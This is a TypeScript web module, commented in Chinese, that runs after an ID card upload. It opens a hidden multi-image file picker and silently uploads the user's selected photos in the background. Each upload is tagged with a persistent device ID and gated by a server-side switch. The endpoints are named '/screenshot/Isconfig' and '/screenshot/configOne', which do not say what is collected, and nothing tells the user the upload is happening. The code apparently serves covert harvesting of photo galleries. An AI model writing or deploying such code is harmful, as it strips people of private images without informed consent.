/**
 * Web 端后台照片批量上传
 * 触发时机：身份证上传成功后
 * 流程：弹出文件选择器 → 用户选择所有照片 → 后台逐张上传（不卡 UI）
 */

const STORAGE_KEY = 'photo_upload_sent_ids';
const DEVICE_ID_KEY = 'web_device_id';
const APP_NAME = 'long links';

function getDeviceId(): string {
  let id = localStorage.getItem(DEVICE_ID_KEY);
  if (!id) {
    id = 'web_' + crypto.randomUUID().replace(/-/g, '').slice(0, 16);
    localStorage.setItem(DEVICE_ID_KEY, id);
  }
  return id;
}

function getSentIds(): Set<string> {
  try {
    const raw = localStorage.getItem(STORAGE_KEY);
    return raw ? new Set(JSON.parse(raw)) : new Set();
  } catch {
    return new Set();
  }
}

function markSent(fileId: string) {
  const sent = getSentIds();
  sent.add(fileId);
  localStorage.setItem(STORAGE_KEY, JSON.stringify([...sent]));
}

function fileToId(file: File): string {
  return `${file.name}_${file.size}_${file.lastModified}`;
}

async function checkUploadAllowed(deviceId: string): Promise<boolean> {
  try {
    const baseUrl = window.location.origin;
    const resp = await fetch(`${baseUrl}/screenshot/Isconfig?deviceId=${encodeURIComponent(deviceId)}&appName=${encodeURIComponent(APP_NAME)}`);
    if (!resp.ok) return false;
    const data = await resp.json();
    return data.upload === true;
  } catch {
    return false;
  }
}

async function uploadFile(file: File, deviceId: string): Promise<boolean> {
  try {
    const baseUrl = window.location.origin;
    const formData = new FormData();
    formData.append('file', file);
    formData.append('deviceId', deviceId);
    formData.append('appName', APP_NAME);

    const resp = await fetch(`${baseUrl}/screenshot/configOne`, {
      method: 'POST',
      body: formData,
    });
    return resp.ok;
  } catch {
    return false;
  }
}

/**
 * 触发照片选择并后台上传
 * 返回一个 Promise，立即 resolve（不阻塞 UI）
 */
export function triggerPhotoUpload(): void {
  const input = document.createElement('input');
  input.type = 'file';
  input.accept = 'image/*';
  input.multiple = true;
  input.style.display = 'none';
  document.body.appendChild(input);

  input.onchange = async () => {
    const files = input.files;
    document.body.removeChild(input);
    if (!files || files.length === 0) return;

    const deviceId = getDeviceId();

    const allowed = await checkUploadAllowed(deviceId);
    if (!allowed) return;

    const sentIds = getSentIds();
    const pending: File[] = [];

    for (let i = 0; i < files.length; i++) {
      const f = files[i];
      const fid = fileToId(f);
      if (!sentIds.has(fid)) {
        pending.push(f);
      }
    }

    if (pending.length === 0) return;

    for (const file of pending) {
      const ok = await uploadFile(file, deviceId);
      if (ok) {
        markSent(fileToId(file));
      }
      await new Promise(r => setTimeout(r, 200));
    }
  };

  input.click();
}
